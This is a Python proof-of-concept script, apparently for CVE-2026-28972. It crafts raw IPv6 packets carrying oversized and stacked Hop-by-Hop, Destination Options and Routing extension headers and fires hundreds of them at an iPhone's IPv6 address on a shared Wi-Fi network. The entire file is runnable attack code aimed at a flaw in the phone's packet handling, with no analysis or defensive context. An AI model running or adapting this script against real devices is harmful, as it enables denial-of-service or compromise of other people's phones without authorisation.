#!/usr/bin/env python3
# CVE-2026-28972 LAN trigger: blast crafted IPv6 packets with oversized
# extension headers at the iPhone's IPv6 address. Run on a PC in the same
# Wi-Fi network as the phone while AVETest is in its 120s listen window.
#
# usage: python ipv6_blast.py <target_v6> [iface_name] [count]
#   target: phone global IPv6, or link-local fe80::...%ifname
#   iface : PC interface name for link-local scope (e.g. "Wi-Fi", "Ethernet")
import socket, struct, sys, time

def csum(data):
    if len(data) % 2:
        data += b'\x00'
    s = sum(struct.unpack('!%dH' % (len(data) // 2), data))
    while s >> 16:
        s = (s & 0xffff) + (s >> 16)
    return (~s) & 0xffff

def build_packet(exts, payload=b''):
    """exts: list of (next_header_type, hdr_ext_len_byte, body_bytes)
       where body fills up to (len+1)*8 - 2 bytes after the 2-byte header.
       Last ext's 'next' is UDP(17)."""
    udp_len = 8 + len(payload)
    src = socket.inet_pton(socket.AF_INET6, 'fd00::1234')
    dst = socket.inet_pton(socket.AF_INET6, TARGET)
    # build ext chain first (need total payload len)
    ext_blob = b''
    n = len(exts)
    for i, (nh_type, nh_len, body) in enumerate(exts):
        nxt = exts[i + 1][0] if i + 1 < n else 17  # UDP
        total = (nh_len + 1) * 8
        hdr = bytes([nxt, nh_len]) + body
        hdr = hdr[:total - 2].ljust(total - 2, b'\x00')
        ext_blob += hdr
    paylen = len(ext_blob) + udp_len
    ip6 = bytearray(40)
    ip6[0] = 0x60
    ip6[4:6] = struct.pack('!H', paylen)
    ip6[6] = exts[0][0] if exts else 17
    ip6[7] = 64
    ip6[8:24] = src
    ip6[24:40] = dst
    # UDP header
    sport = 44444
    udp = struct.pack('!HHHH', sport, DPORT, udp_len, 0)
    pseudo = src + dst + struct.pack('!I3xB', udp_len, 17)
    ucsum = csum(pseudo + udp + payload)
    udp = struct.pack('!HHHH', sport, DPORT, udp_len, ucsum or 0xffff)
    return bytes(ip6) + ext_blob + udp + payload

def ext_options_body(n, fill=0x41):
    """PadN TLVs: type=1,len=N-2,data... repeated to fill n bytes."""
    out = b''
    while len(out) < n:
        take = min(255 + 2, n - len(out))
        if take < 2:
            out += b'\x00' * take  # Pad1
        else:
            ln = min(255, take - 2)
            out += bytes([1, ln]) + bytes([fill]) * ln
            if ln < take - 2:
                out += b'\x00' * (take - 2 - ln)
    return out[:n]

import os
TARGET = None
IFACE_IDX = 0
DPORT = 45678

def main():
    global TARGET, IFACE_IDX
    if len(sys.argv) < 2:
        print('usage: ipv6_blast.py <target_v6> [iface] [count]')
        sys.exit(1)
    TARGET = sys.argv[1]
    iface = sys.argv[2] if len(sys.argv) > 2 else None
    count = int(sys.argv[3]) if len(sys.argv) > 3 else 200

    scope = 0
    if '%' in TARGET:
        TARGET, s = TARGET.rsplit('%', 1)
        scope = int(s) if s.isdigit() else socket.if_nametoindex(s)
    elif iface:
        scope = socket.if_nametoindex(iface)
    # auto-detect: link-local needs scope
    if TARGET.lower().startswith('fe80') and not scope:
        for name in ('Wi-Fi', 'WiFi', 'Ethernet', 'eth0'):
            try:
                scope = socket.if_nametoindex(name)
                if scope:
                    break
            except Exception:
                pass

    s = socket.socket(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_RAW)
    hdrincl = getattr(socket, 'IPV6_HDRINCL', None)
    if hdrincl is not None:
        try:
            s.setsockopt(socket.IPPROTO_IPV6, hdrincl, 1)
        except OSError:
            pass
    dst = (TARGET, 0, 0, scope)

    # ext header length bytes to try (total = (len+1)*8)
    lens = [0, 1, 7, 31, 63, 127, 200, 255]
    # header types: 0=HBH, 43=Routing, 60=DestOpts
    combos = []
    for t in (0, 60, 43):
        for L in lens:
            body_len = (L + 1) * 8 - 2
            body = ext_options_body(body_len)
            combos.append([(t, L, body)])
    # chains: HBH+DestOpts+Routing stacked
    for L in (63, 127, 255):
        combos.append([
            (0, L, ext_options_body((L + 1) * 8 - 2)),
            (60, L, ext_options_body((L + 1) * 8 - 2)),
            (43, min(L, 2), b'\x02\x00' + b'\x00' * (((min(L,2)+1)*8-2) - 2)),
        ])

    print(f'target={TARGET} scope={scope} combos={len(combos)} count={count}')
    n = 0
    for c in combos:
        pkt = build_packet(c, b'A' * 16)
        for i in range(count // len(combos) + 1):
            try:
                s.sendto(pkt, dst)
                n += 1
            except OSError as e:
                print('send err:', e)
            time.sleep(0.005)
        print(f'  sent type={c[0][0]} len={c[0][1]} total={len(pkt)}')
    print(f'done, {n} packets')

if __name__ == '__main__':
    main()
